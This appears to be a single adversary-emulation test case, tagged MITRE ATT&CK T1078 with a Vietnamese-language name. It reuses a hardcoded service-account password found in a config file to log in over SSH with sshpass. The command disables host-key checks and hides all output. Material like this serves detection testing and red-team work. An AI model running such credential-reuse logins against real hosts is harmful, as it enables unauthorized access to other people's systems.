# id: H-T1078-found-cred-reuse
# attack: T1078
# tactic: initial-access
# name: Dùng tài khoản tìm được trong file cấu hình để SSH vào (tài khoản dịch vụ)
# executor: attacker
sshpass -p 'Deploy2024!' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 \
  -o PreferredAuthentications=password "svc-deploy@$TARGET" id >/dev/null 2>&1 || true
